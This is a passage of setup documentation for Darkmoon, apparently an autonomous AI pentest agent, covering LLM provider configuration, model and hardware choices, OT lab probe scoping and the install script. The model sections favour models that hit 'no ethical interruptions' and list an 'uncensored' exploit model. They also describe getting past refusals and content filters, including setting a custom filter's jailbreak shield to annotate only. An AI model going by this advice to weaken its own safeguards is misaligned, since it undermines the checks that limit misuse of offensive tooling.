## II.3. Configuration of environment variables

LLM provider configuration is no longer done in `docker-compose.yml`. It is now handled interactively by `install.sh`, which generates a `.opencode.env` file at the root of the project. This file is automatically loaded by Docker Compose at startup.

[Back to Summary](#summary)

### II.3.a Interactive configuration via install.sh

On first run (or with `--init`), `install.sh` prompts you to choose between a **cloud provider**, a **local model**, an **on-prem Anthropic-compatible endpoint** or **Azure AI Foundry / Azure OpenAI**:

```bash
./install.sh           # skip form if .opencode.env already configured
./install.sh --init    # force reconfiguration
./install.sh --help    # show usage
```

**Cloud provider example:**

```
[1] Cloud provider                (Anthropic, OpenRouter, OpenAI, etc.)
[2] Local model                   (Ollama, llama.cpp / llama-server)
[3] On-prem Anthropic-compatible  (custom ANTHROPIC_BASE_URL)
[4] Azure AI Foundry / Azure OpenAI  (Kimi, GPT, DeepSeek, Grok... deployed in your Azure resource)

Your choice [1/2/3/4]: 1
Provider name (e.g. anthropic): anthropic
Model name    (e.g. claude-opus-4-7): claude-opus-4-7
API key: ****
```

The provider name is the opencode provider id (`anthropic`, `openai`, `openrouter`, `mistral`...), not a display
name: the model is built as `<provider>/<model>`. A name outside `^[A-Za-z0-9._-]+$` (« Mistral AI », for example) is
refused and asked again; a name containing « azure » or « foundry » continues with option `[4]`.

**Local model example (llama.cpp):**

```
Your choice [1/2/3/4]: 2
Local engine [1/2/3]: 2
Base URL [http://localhost:8080/v1]: http://localhost:8001/v1
Model name (e.g. glm-4.6:32b): Qwen2.5-Coder-32B-Instruct-Q4_K_M.gguf
```

**On-prem Anthropic-compatible example:**

Use this when you host a model behind an endpoint that speaks the **Anthropic Messages API** (`/v1/messages`) at a custom URL — e.g. an internal Claude gateway or proxy. This differs from option `[2]`, which targets **OpenAI-compatible** endpoints (`/v1/chat/completions`).

```
Your choice [1/2/3/4]: 3
Base URL (e.g. https://llm.corp.tld/my-model/v1): https://llm.corp.tld/my-model/v1
Model name (e.g. claude-opus-4-6): claude-opus-4-6
API key (optional — leave empty if none): ****
```

**Azure AI Foundry / Azure OpenAI example:** paste the endpoint as the Azure portal shows it (the project endpoint
`https://<resource>.services.ai.azure.com/api/projects/<project>`, `*.openai.azure.com` or `*.cognitiveservices.azure.com`)
or the bare resource name, then the **deployment** name (Models + endpoints; it can differ from the model name). A
provider name such as « Azure AI Foundry » typed in option `[1]` continues here. The host given is the host called:
an endpoint on `*.services.ai.azure.com` or `*.cognitiveservices.azure.com` (project endpoint included) is kept in
`AZURE_BASE_URL` and requests go to `https://<resource>.services.ai.azure.com/openai/v1/responses`; a resource name or
a `*.openai.azure.com` endpoint calls `https://<resource>.openai.azure.com/openai/v1/...` as before. The end of the
installation prints the endpoint called and the host to allow in an outbound firewall (`<host>:443`).

```
Your choice [1/2/3/4]: 4
Endpoint or resource name: https://my-resource.services.ai.azure.com/api/projects/my-project
Deployment name (e.g. Kimi-K2-Thinking, gpt-5): Kimi-K2-Thinking
API key (Keys and Endpoint, KEY 1): ****
```

> [!NOTE]
> The model name must be a **recognized Claude model id** (e.g. `claude-opus-4-6`) — opencode routes it through its native Anthropic provider, and your endpoint maps it to the actual served model (often via the base URL path). The API key is **optional**: leave it empty for keyless endpoints (a harmless placeholder is written so the Anthropic SDK stays happy).

[Back to Summary](#summary)

### II.3.b Generated .opencode.env file

**Cloud provider:**

```env
# Darkmoon — LLM cloud provider config
OPENROUTER_PROVIDER=anthropic
OPENCODE_MODEL=claude-opus-4-7
OPENROUTER_API_KEY=***REMOVED***
```

**Local model:**

```env
# Darkmoon — LLM local provider config
OPENCODE_LOCAL_MODE=true
OPENCODE_LOCAL_PROVIDER_ID=llama.cpp
OPENCODE_LOCAL_PROVIDER_NAME=llama-server (local)
OPENCODE_LOCAL_BASE_URL=http://localhost:8001/v1
OPENCODE_LOCAL_MODEL=Qwen2.5-Coder-32B-Instruct-Q4_K_M.gguf
# Optional — API key for authenticated OpenAI-compatible endpoints (Bearer auth).
# Such endpoints usually require /v1 in OPENCODE_LOCAL_BASE_URL above.
OPENCODE_LOCAL_API_KEY=sk-...
```

**Azure AI Foundry / Azure OpenAI (native mode, opencode's built-in `azure` provider):**

```env
# Darkmoon — Azure AI Foundry / Azure OpenAI
AZURE_RESOURCE_NAME=my-resource      # <resource>.openai.azure.com / .services.ai.azure.com / .cognitiveservices.azure.com
AZURE_API_KEY=...
AZURE_MODEL=my-deployment            # the deployment name
# Optional — the host called (default <resource>.openai.azure.com); set it with ./darkmoon.sh azure endpoint <url>
# AZURE_BASE_URL=https://my-resource.services.ai.azure.com/openai/v1
# Optional — chat/completions instead of the Responses API, for a deployment that does not serve it
# AZURE_USE_COMPLETION_URLS=true
```

**On-prem Anthropic-compatible:**

```env
# Darkmoon — on-prem Anthropic-compatible LLM config
ANTHROPIC_BASE_URL=https://llm.corp.tld/my-model/v1
ANTHROPIC_MODEL=claude-opus-4-6
# Optional — leave the placeholder value for keyless endpoints.
ANTHROPIC_API_KEY=sk-...
```

[Back to Summary](#summary)

### II.3.c Role of the variables

**Cloud provider variables:**

| Variable              | Role                        |
| --------------------- | --------------------------- |
| `OPENROUTER_PROVIDER` | LLM provider name           |
| `OPENCODE_MODEL`      | Exact model used            |
| `OPENROUTER_API_KEY`  | Provider API key            |

**Local model variables:**

| Variable                      | Role                                      |
| ----------------------------- | ----------------------------------------- |
| `OPENCODE_LOCAL_MODE`         | Set to `true` to enable local mode        |
| `OPENCODE_LOCAL_PROVIDER_ID`  | Provider ID (`ollama`, `llama.cpp`, etc.) |
| `OPENCODE_LOCAL_PROVIDER_NAME`| Display name                              |
| `OPENCODE_LOCAL_BASE_URL`     | OpenAI-compatible endpoint URL            |
| `OPENCODE_LOCAL_MODEL`        | Model name served by the local server     |
| `OPENCODE_LOCAL_API_KEY`      | Optional Bearer key of the endpoint       |
| `OPENCODE_LOCAL_NPM`          | Optional adapter: `@ai-sdk/openai-compatible` (default, `chat/completions` with `max_tokens`) or `@ai-sdk/openai` (Responses API, for OpenAI reasoning models behind OpenAI's own API or an OpenAI-native proxy). Any other value falls back to the default with a warning |
| `OPENCODE_LOCAL_AZURE_NATIVE` | `false` keeps an Azure URL on the generic adapter (see below)   |

**Azure AI Foundry / Azure OpenAI variables (native mode):**

| Variable                    | Role                                                                  |
| --------------------------- | --------------------------------------------------------------------- |
| `AZURE_RESOURCE_NAME`       | Azure resource name (the first label of the endpoint host)            |
| `AZURE_API_KEY`             | Resource key, read from the environment (never written to `opencode.json`) |
| `AZURE_MODEL`               | Deployment name                                                       |
| `AZURE_BASE_URL`            | Optional host called instead of `<resource>.openai.azure.com` (same v1 API on `.services.ai.azure.com` / `.cognitiveservices.azure.com`). Any address the Azure / Foundry portal shows is accepted and only its host is kept: project endpoint `/api/projects/<project>`, full Target URI (`/openai/deployments/<d>/chat/completions?api-version=…`, `/models/chat/completions?…`, `/openai/v1/responses`), trailing slash, `:443`, capitals, the host alone without `https://`; a resource name alone gives `<resource>.openai.azure.com`. Stored and used as `https://<resource>.<suffix>/openai/v1`. Refused, only to protect the key: a host other than `<resource>.(openai\|services.ai\|cognitiveservices).azure.com` (look-alikes included), `http://`, a user name in the URL, a port other than 443, a non-ASCII or control character (ignored with a warning) |
| `AZURE_USE_COMPLETION_URLS` | `true` = `chat/completions` instead of the Responses API              |

A local / custom URL on `*.openai.azure.com`, `*.services.ai.azure.com` or `*.cognitiveservices.azure.com` is switched to the native Azure mode automatically (the generic OpenAI-compatible adapter sends `max_tokens`, which OpenAI reasoning deployments reject with `Use 'max_completion_tokens' instead`). Never hand-edit or bind-mount the generated `opencode.json`: it is rewritten at every start.

*Added 2026-11-22 (PR #77).* Details of the native Azure mode:

- **Automatic switch.** With `OPENCODE_LOCAL_MODE=true` and an Azure `OPENCODE_LOCAL_BASE_URL`, the resource name is
  taken from the host, the deployment from `OPENCODE_LOCAL_MODEL`, and the key from `OPENCODE_LOCAL_API_KEY` (unless
  `AZURE_API_KEY` is set). The log says *Local provider URL is an Azure resource endpoint: using the native Azure
  provider*. An existing `.opencode.env` made with a custom URL on Azure therefore works with no edit.
- **The key is never written** to `opencode.json`: the file references it (`{env:AZURE_API_KEY}` or
  `{env:OPENCODE_LOCAL_API_KEY}`), and the start-up log shows `AZURE_*` key variables as `REDACTED`.
- **Names are checked.** `AZURE_RESOURCE_NAME` takes letters, digits and `-`; `AZURE_MODEL` letters, digits and
  `-` `.` `_` `:`. Otherwise the log warns *Azure mode not applied*.
- **Priority:** explicit Azure (`AZURE_RESOURCE_NAME` + `AZURE_MODEL`), then an Azure custom URL, then the local
  provider, then the on-prem Anthropic-compatible endpoint, then the cloud provider.
- **`OPENCODE_LOCAL_NPM`** accepts only adapters bundled in the opencode binary (nothing is downloaded).
- **The host given is the host called** *(added 2026-12-29)*. A firewall may open only
  `<resource>.services.ai.azure.com`. `AZURE_BASE_URL` makes the agent call it (`baseURL` replaces `resourceName` in
  `opencode.json`; `@ai-sdk/azure` then calls `<baseURL>/responses` or `/chat/completions` with the `api-key` header and
  no `api-version`). An Azure custom URL keeps its own host too. To change the host of an existing installation:

  ```bash
  ./darkmoon.sh azure endpoint https://<resource>.services.ai.azure.com/api/projects/<project>   # any portal address, or the host alone
  ./darkmoon.sh azure endpoint <resource> services.ai   # the resource name and the host suffix
  ./darkmoon.sh azure                    # deployment, API and endpoint called
  ./darkmoon.sh azure endpoint --reset   # removes AZURE_BASE_URL: back to <resource>.openai.azure.com (or to the host of an Azure custom URL)
  ```

  It keeps the host of any portal address (refused only: a non-Azure host, `http://`, a user name, another port,
  non-ASCII; the message says what to paste), writes
  `.opencode.env` and recreates the `opencode` container; the same value again changes nothing. Without the variable
  the generated configuration is unchanged.
- **Apply a change** to `.opencode.env` with `docker compose up -d` (the `opencode` container is recreated with the new
  values; re-running `install.sh` is not needed).

**On-prem Anthropic-compatible variables:**

| Variable             | Role                                                            |
| -------------------- | --------------------------------------------------------------- |
| `ANTHROPIC_BASE_URL` | Custom endpoint speaking the Anthropic Messages API (`/v1/messages`) |
| `ANTHROPIC_MODEL`    | Recognized Claude model id, mapped to the served model by the endpoint |
| `ANTHROPIC_API_KEY`  | API key — optional (placeholder written for keyless endpoints)  |

> [!IMPORTANT]
> No secret is stored in the Docker image or in `docker-compose.yml`. All credentials are isolated in `.opencode.env` which is excluded from version control.

> [!NOTE]
> For local models, the local server (Ollama or llama.cpp) must be running and accessible **before** starting the Darkmoon stack. The local server must be on the same Docker network as the `opencode` container. See [network configuration](#) for details.

[Back to Summary](#summary)

### II.3.d Compatible Models & Hardware

Darkmoon is a **fully autonomous** pentest agent: a single campaign chains hundreds to thousands of tool calls, spawns sub-agents, and must drive the whole methodology (Discovery → Validation → Reporting → Finalization) to completion on its own. This places a hard requirement on the underlying LLM — it must be excellent at long-horizon reasoning and strict, repeated tool-calling.

> [!IMPORTANT]
> **Ideal conditions — Claude Opus 4.6 / 4.7.** Darkmoon is built and tuned around frontier models. **Claude Opus 4.7** (or 4.6) is the reference configuration and delivers the most complete scans, the deepest exploitation chains, and the most reliable reports. If you want Darkmoon to perform as designed, use Opus 4.6 / 4.7.

> [!IMPORTANT]
> **Anthropic cyber-safety restrictions — Claude Opus 4.6 is the most stable choice.** Recent Anthropic models ship security *classifiers* that can **interrupt, refuse, or silently downgrade** offensive-security tasks (reconnaissance, PoC, exploitation) **even on authorized engagements** with the scope/authorization in context. **Fable 5 / Mythos 5** silently fall back to a weaker model on cyber-flagged requests, and in our own testing **Opus 4.8 hit these limits mid-assessment**, whereas **Claude Opus 4.6 ran the full assessment end-to-end** — broad vulnerability coverage, no ethical interruptions, no fallback. **For Darkmoon, Claude Opus 4.6 is the recommended, most stable model.**
>
> Darkmoon is intended for **authorized** security testing only.
>
> **Optional but recommended (not required — Darkmoon works without it):** if you can, apply to Anthropic's **Cyber Verification Program (CVP)**. Once approved, dual-use cyber activities (e.g. vulnerability exploitation, offensive-security tooling) are **no longer blocked by default** for your approved **organization**, which further reduces false-positive interruptions on legitimate work. Note that the approval is **per-organization** (each org must apply separately), and **prohibited-use** activities (e.g. mass data exfiltration, ransomware development) remain blocked regardless of CVP status.

#### Why small models do not work

A 7B or 13B model (e.g. a generic `llama3`, a 7B coder, `gpt-oss-20b`) cannot hold the autonomous loop: it emits malformed tool calls, loses track over long sessions, and never reaches the final `finish_scan` / campaign-finalization step. The visible symptom is a campaign that stays in **`Unknown`** forever and a scan that never reaches *Finished*. **This is a model-capability limit, not a Darkmoon bug.**

#### Cloud models (recommended)

| Model               | Provider  | Status                                        |
| ------------------- | --------- | --------------------------------------------- |
| `claude-opus-4-7`   | Anthropic | **Reference — optimal**                       |
| `claude-opus-4-6`   | Anthropic | Recommended                                   |
| `claude-sonnet-4-6` | Anthropic | Good (faster / cheaper, slightly less depth)  |

#### ★ Local Opus-class equivalents (highlighted)

If you need an on-premise / air-gapped deployment but want results as close as possible to Claude Opus 4.6 / 4.7, use one of these **frontier-grade open-weight** models. They are large Mixture-of-Experts models that top the agentic and function-calling leaderboards (Berkeley Function Calling Leaderboard, SWE-Bench) in 2026 — the only open models that reliably drive Darkmoon's autonomous loop end-to-end.

| Model                                          | Size (total / active) | Why it qualifies                                                       | HuggingFace                                |
| ---------------------------------------------- | --------------------- | ---------------------------------------------------------------------- | ------------------------------------------ |
| **`DeepSeek-V3.2`** / `V4-Pro`                 | 671B MoE / 37B active | Near-frontier reasoning, native “thinking with tools” tool-calling     | `deepseek-ai/DeepSeek-V3.2`                |
| **`Kimi-K2-Thinking`** (K2.6)                  | 1T MoE / 32B active   | Best-in-class agentic intelligence, 256K context                       | `moonshotai/Kimi-K2-Thinking`              |
| **`GLM-4.6`** (GLM-4.7 / GLM-5 family)         | 357B MoE / 32B active | Strongest all-round open coding/agentic model, 200K context            | `zai-org/GLM-4.6`                          |
| **`Qwen3-Coder-480B-A35B-Instruct`**           | 480B MoE / 35B active | SOTA open agentic tool-use, comparable to Claude Sonnet 4, 256K–1M ctx | `Qwen/Qwen3-Coder-480B-A35B-Instruct`      |

> These flagship models are the **recommended local target if you want Opus-class behaviour**. At full precision they need a multi-GPU server, but quantized GGUF builds (2–4 bit) run on a high-end workstation with MoE offloading — see hardware below.

#### Local models — efficient single-workstation options

When a multi-GPU server is not available, these run on a single high-end GPU while still completing real campaigns (MoE designs keep only a few billion parameters active per token):

| Model                          | Size (total / active) | Notes                                                                   | HuggingFace                              |
| ------------------------------ | --------------------- | ----------------------------------------------------------------------- | ---------------------------------------- |
| `Qwen3-Coder-30B-A3B-Instruct` | 30B MoE / 3B active   | Best efficiency — fits a single 24 GB GPU, strong agentic tool-use      | `Qwen/Qwen3-Coder-30B-A3B-Instruct`      |
| `Qwen3-Coder-Next`             | MoE                   | Highest capability-per-active-parameter                                 | `Qwen/Qwen3-Coder-Next`                  |
| `Qwen2.5-Coder-32B-Instruct`   | 32B dense             | Dense fallback, excellent tool-calling                                  | `Qwen/Qwen2.5-Coder-32B-Instruct`        |

#### Security / pentest-specialised models

Models fine-tuned for offensive security write deeper exploit code and reason about CVEs more directly. They are best used *in addition* to a strong agentic driver — on their own the smaller ones still won't sustain a full autonomous campaign.

| Model                       | Focus                                                          | HuggingFace / source        |
| --------------------------- | -------------------------------------------------------------- | --------------------------- |
| `WhiteRabbitNeo` (Deep Hat) | Uncensored red/blue-team, exploit generation, CVE reasoning    | `WhiteRabbitNeo/*` · deephat.ai |

> [!WARNING]
> **Not supported for autonomous campaigns:** any small model (7B / 13B coders, `gpt-oss-20b`, generic `llama3`, Phi, Gemma 9B, the older WhiteRabbitNeo-13B, etc.). Fine for quick experiments, but they will not finish a real campaign — the scan stays in `Unknown`.

#### Recommended hardware (local inference)

The Opus-class models above are 355B–1T-parameter MoE. Figures assume the listed quantization and a single concurrent campaign; more VRAM / additional GPUs shorten run time and raise precision.

| Target                                                                                                  | VRAM                                          | System RAM   | Example hardware                                  |
| ------------------------------------------------------------------------------------------------------- | --------------------------------------------- | ------------ | ------------------------------------------------- |
| Opus-class MoE — **full precision** (DeepSeek-V3.2, Kimi K2, GLM-4.6, Qwen3-Coder-480B)                 | multi-GPU, ≥ 8× 80 GB (up to 16–32× H100)     | 512 GB – 1 TB+ | H100 / H200 NVLink server                        |
| Opus-class MoE — **4-bit GGUF** (workstation, MoE offload)                                              | 1× 40–48 GB                                   | ~256 GB      | A6000 / RTX 6000 Ada + 256 GB RAM                 |
| Opus-class MoE — **2-bit GGUF** (slow, workstation)                                                     | 1× 24 GB                                      | 128 GB       | RTX 4090 + 128 GB RAM (~few tok/s)                |
| Efficient MoE 30B-A3B (Qwen3-Coder-30B-A3B)                                                             | ~16–24 GB                                     | 32–64 GB     | RTX 4090 / 3090 — fast, single GPU                |
| Dense 32B (Qwen2.5-Coder-32B, Q4)                                                                       | ~22–24 GB                                     | 32–64 GB     | RTX 4090 / 3090, A5000                            |

> VRAM / RAM figures for GLM-4.6 quantization are from Unsloth & apxml; MoE “active parameters” explain why a 30B-A3B model runs far lighter than a 32B dense model.

#### Ideal on-premise workstation (single-GPU)

- **GPU:** NVIDIA RTX 4090 24 GB minimum — RTX 6000 Ada / A6000 48 GB to run Opus-class MoE in 4-bit
- **CPU:** 16+ cores (Ryzen 9 / Threadripper / Core i9)
- **RAM:** 128 GB (256 GB for 4-bit Opus-class MoE offload)
- **Disk:** NVMe SSD, 200 GB+ free (Docker images + quantized weights — a 4-bit 355B model is ~135–200 GB)
- **OS:** Linux x86_64 (native preferred; WSL2 supported)

#### Public benchmark: what it says and what it does not

Darkmoon's LLM pentest study on OWASP Juice Shop is public: the
[article](https://dark-moon.org/blog/llm-pentesting-benchmark/) and the data, protocol and scoring code in
[Darkmoon-Benchmarks](https://github.com/ASCIT31/Darkmoon-Benchmarks) (study `llm-pentest-juice-shop-2026`). It
covers 21 runs of 16 configurations on one target. The best single runs collected about 11% of the available points:
43 points (Darkmoon open-source CLI with `claude-sonnet-4-6`, 16 challenges, 118.8 active minutes, USD 17.44 with
97.6% of the prompt tokens served from cache) and 42 points (`kimi-k3`, tool not recorded). For the fifteen other
configurations the tool is not recorded and there are at most two runs each (for example `deepseek-v4-pro` 17 points,
`gpt-5.6-sol` 4 and 1 points, `gpt-5.3-codex` 2 points). The study states itself that this dataset **cannot crown a
model**: run lengths were set by the operator and repeated runs solve different challenges. It scores solved
challenges only and says nothing about refusals.

#### Verified on Azure AI Foundry (2026-11-22)

Tested with the native Azure mode on a Foundry subscription of ours, against a lab target:

| Foundry deployment | Result |
|---|---|
| Kimi K3.1 Pro | Full campaigns: specialist sub-agent dispatched, findings pushed, campaign finalised (4 findings in native Azure mode). |
| gpt-5.3-codex | Campaign started and a specialist dispatched that ran its own commands on the lab (smoke check, stopped once verified). |
| gpt-5-mini | Campaigns ran and never refused (0 of 9), with shallow results (2 to 6 commands, 0 to 2 findings). |
| gpt-oss-120b | Campaign started, but its specialist sub-agent returned an empty result: too weak for the specialist role. |
| DeepSeek V4 Pro | Not run: it needs a tokens-per-minute (TPM) quota above Darkmoon's first prompt, about **40K tokens**. With a 20K TPM quota every call is rejected with HTTP 429. |
| Claude through Foundry | Not validated: the Azure Marketplace purchase step was refused on our test subscription. |

**Which model to use.** The reference stays Claude Opus 4.7 / 4.6, then Claude Sonnet 4.6. On Azure AI Foundry, use
**Kimi K3.1 Pro**, or **DeepSeek V4 Pro** with enough TPM quota for a ~40K-token first prompt.

#### When the model declines the task

A model can decline an offensive-security task in its own words; GPT models are the most likely to. A user report
showed an OpenAI model on Azure AI Foundry answering, right after the session handshake, that it could not run an
autonomous exploit-testing campaign. This is the model's own safety behaviour, **not a Darkmoon guard**: no Darkmoon
prompt asks the model to refuse. In our own Foundry tests,
gpt-5-mini, gpt-5.3-codex, gpt-oss-120b and Kimi K3.1 Pro never declined. A content filter is something else: when
Azure blocks a request or a response, the provider returns an error and the run ends as failed with that error (in our
tests, Azure's default content filter blocked one response of a headless-browser sub-agent).

What you can do:

- **Switch model** to one of the models above.
- **OpenAI "Trusted Access for Cyber"**: vetted access to more permissive models for cyber work, through the OpenAI
  API (not Azure). Enterprise intake: <https://openai.com/form/enterprise-trusted-access-for-cyber/>.
- **Microsoft Foundry "Limited Access"**: modified content filters (guardrails) and modified abuse monitoring are
  granted on application, to customers managed by a Microsoft account team or in an eligible programme:
  <https://learn.microsoft.com/en-us/azure/foundry/responsible-ai/openai/limited-access>.
- **Foundry custom content filter (Guardrails)**, without any application: a custom policy with every harm threshold
  at High and the jailbreak shield and protected-material (text) filters set to annotate only, attached to the
  deployment. Foundry accepted such a policy on our subscription without approval; its effect on a campaign has not
  been measured.
- Anthropic models: see the Cyber Verification Program note above.

> [!NOTE]
> **No server-grade GPU?** Use the cloud path with `claude-opus-4-7` — zero local hardware, best results. Local Opus-class models are for fully air-gapped / on-premise constraints; for a single 24 GB GPU, `Qwen3-Coder-30B-A3B` is the most practical starting point.

[Back to Summary](#summary)

### OT/EV lab probes (`darkmoon_ot_probe`, `.opencode.env`)

The OT/EV specialists (industrial-ics, building-automation, scada-industrial-data, ev-charging, iso15118-pnc,
robotics-autonomous-systems) can send **catalogued, non-destructive read / identification requests** (Modbus reads,
S7 / EtherNet/IP / BACnet / KNX / OPC UA identification, one HTTP GET, an OCPP WebSocket handshake) to a **lab** you
authorise. Writes, commands, actuation and fuzzing do not exist in the tool. It is **disabled** unless you declare the
lab in `.opencode.env`, then `darkmoon restart`:

```
# lab networks / hosts (comma or space separated). RFC 1918 / ULA networks (at most /16, /48); a public address only
# as a single host (/32, /128). One invalid entry disables the tool.
DARKMOON_OT_LAB_SCOPE=10.20.0.0/24,192.168.56.10
# optional: non-standard ports, per protocol (default = the standard port: modbus 502, s7 102, enip 44818,
# iec61850 102, bacnet 47808, knx 3671, opcua 4840, http/ocpp 80 and 443). Ports 20000 (DNP3) and 2404
# (IEC 104) are always refused.
DARKMOON_OT_LAB_PORTS=modbus=5020,ocpp=9000
# optional budgets: frames per device (50), ms between two probes of a device (1000), frames per MCP server (500)
DARKMOON_OT_LAB_MAX_FRAMES=50
DARKMOON_OT_LAB_MIN_INTERVAL_MS=1000
DARKMOON_OT_LAB_MAX_TOTAL_FRAMES=500
# REQUIRED to probe: the class of the environment you assess (lab | simulator | production). Unset = production,
# where darkmoon_ot_probe refuses every call even with a lab scope (NIST SP 800-53 CA-8: no active test on production).
DARKMOON_ENVIRONMENT_CLASS=lab
```

Notes: declare only lab / simulator networks — the scope is your declaration, Darkmoon cannot check that a network is
a lab, and a read can still load a fragile real controller. Do not put the Darkmoon containers' own network in the
scope. The Toolbox runs on the host network: the host's addresses and loopback are refused, so target the lab
container's IP (not a port published on the host). Emergency stop: `docker exec darkmoon touch
/run/darkmoon-ot-probe.STOP`. This is not a kernel isolation: other tools of the Toolbox can still reach the same
networks; the guarantee is about what this tool can emit.

**Validation type of a finding (proof class, server field).** Every finding carries `proof_class`, shown as
« Validation » in the report: `observed_in_artefact` (seen only in an artefact you provided: never reported as
confirmed or exploited, its status is capped to « to confirm »), `identified_live`, `confirmed_lab` (a probe answered
in an environment declared `lab` or `simulator`) or `consequence_demonstrated` (exploited). The class the agent
declares is only ever lowered by the server, per finding: without a ledger it is never above `identified_live` (declared), and a finding whose evidence only cites `darkmoon_ot_assess` is `observed_in_artefact`. Community has no run ledger: the proof class of a finding is the agent's declaration (labelled « declared »), capped by the rules below. Each probe answer and finding also records the
`environment_class`. A link between two findings, and an attack path, is `demonstrated` only when the server qualified
it on operations of the run ledger; otherwise it is `observed_in_evidence` (server rule on the findings' evidence) or
`hypothetical`.

### Prompt caching best practices (`.opencode.env`)

Prompt caching is a **provider-side** feature. On Darkmoon's long autonomous runs the invariant context (system prompt, playbook, tool definitions) repeats every turn, so caching lets the provider bill that stable prefix at its cheaper cache-read rate instead of re-charging it in full each turn — but it only fires when the provider is declared with its **native** SDK, so `.opencode.env` decides whether you pay the full input price or the cached price. DarkMoon publishes **no reduction figure**: the actual saving depends entirely on your provider's pricing, your workload and how stable the prefix stays.

**Golden rule — for Claude, route through the native `anthropic` provider, never a `local` / OpenAI-compatible one.** Caching hinges on `cache_control`, which opencode emits in Anthropic-native form only when the provider id is `anthropic`. Declaring a custom / `local` provider (`@ai-sdk/openai-compatible`) — even pointed at `api.anthropic.com` — sends the marker in OpenAI form, which Anthropic's OpenAI-compat endpoint ignores, so **caching is silently disabled** (you pay the full input price).

Recommended `.opencode.env` for Anthropic (any Claude model — caching is tied to the provider, not the model):

```env
# Native Anthropic provider -> prompt caching ON
OPENCODE_LOCAL_MODE=false
ANTHROPIC_BASE_URL=https://api.anthropic.com
ANTHROPIC_MODEL=claude-sonnet-5        # or claude-opus-..., etc.
ANTHROPIC_API_KEY=sk-ant-...
```

| Backend | Caching | How to configure |
| --- | --- | --- |
| Anthropic (Claude) | yes | native `anthropic` provider: `ANTHROPIC_BASE_URL` + `ANTHROPIC_MODEL` |
| OpenAI | yes (automatic) | server-side, nothing to set |
| On-prem Anthropic-native gateway | yes | declare as `anthropic`: point `ANTHROPIC_BASE_URL` at the gateway |
| `local` / OpenAI-compatible -> Anthropic compat endpoint | no | avoid — caching disabled; use the native `anthropic` provider |
| Generic OpenAI-compatible gateway (vLLM, proxy) | usually no | only if the backend itself implements caching |

> [!TIP]
> Verify on the Anthropic Console **Usage -> Prompt caching** page — cache-read / cache-write tokens should be non-zero. `apply-settings.sh` also logs a warning when it detects a `local` provider pointed at an Anthropic endpoint.

> [!NOTE]
> **Safety & invalidation.** Caching is purely a provider-side billing and latency optimization — it never changes prompts, tool execution, findings or report content. It keys on a **byte-identical prompt prefix**, so any change to that prefix (editing the system prompt/playbook, or a per-turn value such as the date sitting inside it) invalidates the cache and forces a fresh, full-price write on the next turn.

## II.4. Automatic generation of OpenCode files

On first launch, Darkmoon :

1. reads the variables,
2. automatically generates :
   - `opencode.json`,
   - `auth.json`,

3. configures the main agent,
4. initializes OpenCode.

All of this is done by the script :

```
conf/apply-settings.sh
```

> [!IMPORTANT]
> You **do not need to generate anything manually**.

You can choose not to fill in the variables, in which case the default opencode model `opencode/big-pickle` will be executed

[Back to Summary](#summary)

## II.5. Volumes and persistence

Configuration files are persisted via Docker volumes.

[Back to Summary](#summary)

### II.5.a Important volumes

```yaml
- ./darkmoon-settings:/root/.config/opencode/:rw
- ./darkmoon-settings:/root/.local/share/opencode/:rw
```

*Updated 2026-11-22 (PR #79).* `darkmoon-settings/agents` is no longer mounted on `/root/.opencode/agents`. It is
reached through the first mount (`/root/.config/opencode/agents`) and holds only your own agents: an overlay on the
agents shipped in the image (see [V.6.b](#v6b-after-build-your-agents-in-darkmoon-settingsagents-overlay)). A
`docker-compose.yml` that still has the third line is the layout from before the overlay: the start log warns about it.

[Back to Summary](#summary)

### II.5.b What this allows

- Modify the configuration **without rebuild**
- Add AI agents, or replace a shipped agent with your own version (overlay)
- Keep logs and OpenCode state

## II.6. Build and launch Darkmoon

### II.6.a Building the images


#### Using install.sh

#### 🧹 Clean Install & Stack Reset: `install.sh`

Darkmoon provides a dedicated installation and recovery script:

```bash
./install.sh
```

This script is designed to **fully reset and recreate the Darkmoon Docker stack** in a clean and deterministic way.

It is useful both for **initial setup** and for **recovering from Docker-related issues**.

---

##### What the script does

When executed, `install.sh` performs the following operations:

1. **Checks prerequisites**

   * verifies that **Docker** is installed,
   * verifies that the **Docker daemon is running**,
   * verifies that **Docker Compose v2** is available.

   If any requirement is missing, the script stops and displays installation instructions.

2. **Stops the running stack**

   ```bash
   docker compose down --remove-orphans --volumes --rmi all
   ```

   This stops all containers and removes:

   * containers,
   * networks,
   * volumes,
   * images associated with the compose stack.

3. **Removes local bind mounts**

   The following directories are cleared to ensure a clean environment (on an existing install they are moved to a
   timestamped backup after your confirmation, see [Re-running install.sh](#re-running-installsh-on-an-existing-install)):

   * `./data`
   * `./darkmoon-settings`
   * `./workflows`

4. **Cleans Docker build cache**

   ```bash
   docker builder prune -f
   ```

   This removes cached build layers that could cause inconsistent builds.

   > [!WARNING]
   > `docker builder prune -f` empties the build cache of the **whole Docker host**, not only Darkmoon's: other
   > projects built on the same machine lose their cached layers (their next build is slower; no image, container or
   > volume is removed by this step). On a shared host, run `install.sh` when this is acceptable. An update does not
   > need `install.sh` ([II.12](#ii12-updating-resuming-a-session-and-rolling-back)).

5. **Rebuilds all images from scratch**

   ```bash
   docker compose build --no-cache
   ```

   This guarantees that all images are rebuilt without using previous layers.

6. **Recreates the Darkmoon stack**

   ```bash
   docker compose up -d --force-recreate
   ```

   Containers are recreated and started in detached mode.

---

##### Re-running `install.sh` on an existing install

*Added 2026-11-22 (PR #80).* When `./data`, `./darkmoon-settings` or `./workflows` already hold files, `install.sh`
stops before touching anything and shows what a rebuild would delete:

- each folder with its number of files;
- every agent in `darkmoon-settings/agents/` that is not a shipped default, flagged `(custom)` (new) or
  `(modified)` (differs from `conf/agents/`);
- a reminder that `.opencode.env` is kept unless you pass `--init`.

It then asks `Continue? [y/N]` on the terminal (`/dev/tty`). The default is **No**: the install stops with
*Aborted: nothing was deleted.* and a hint to copy `darkmoon-settings` first. Without a terminal (CI, cron) it stops
the same way, unless you pass `--yes` (`-y`) or set `DARKMOON_ASSUME_YES=1`.

On **yes**, the folders are not deleted: each one is moved to `<folder>.backup-<YYYYMMDD-HHMMSS>` next to
`install.sh` (if a move fails, the install stops and nothing is deleted). At the end the installer prints where your
previous settings are, for example:

```bash
cp darkmoon-settings.backup-<date>/agents/my-agent.md darkmoon-settings/agents/
```

The backups are never removed by Darkmoon; delete them yourself once you no longer need them.

##### When to use `install.sh`

This script should be used when:

* performing the **initial installation** of Darkmoon,
* Docker builds fail unexpectedly,
* volumes or bind mounts become inconsistent,
* configuration files were modified,
* switching **LLM providers or models**,
* troubleshooting Docker-related issues.

It guarantees that the stack is rebuilt from a **clean state**.

---

##### What it ensures

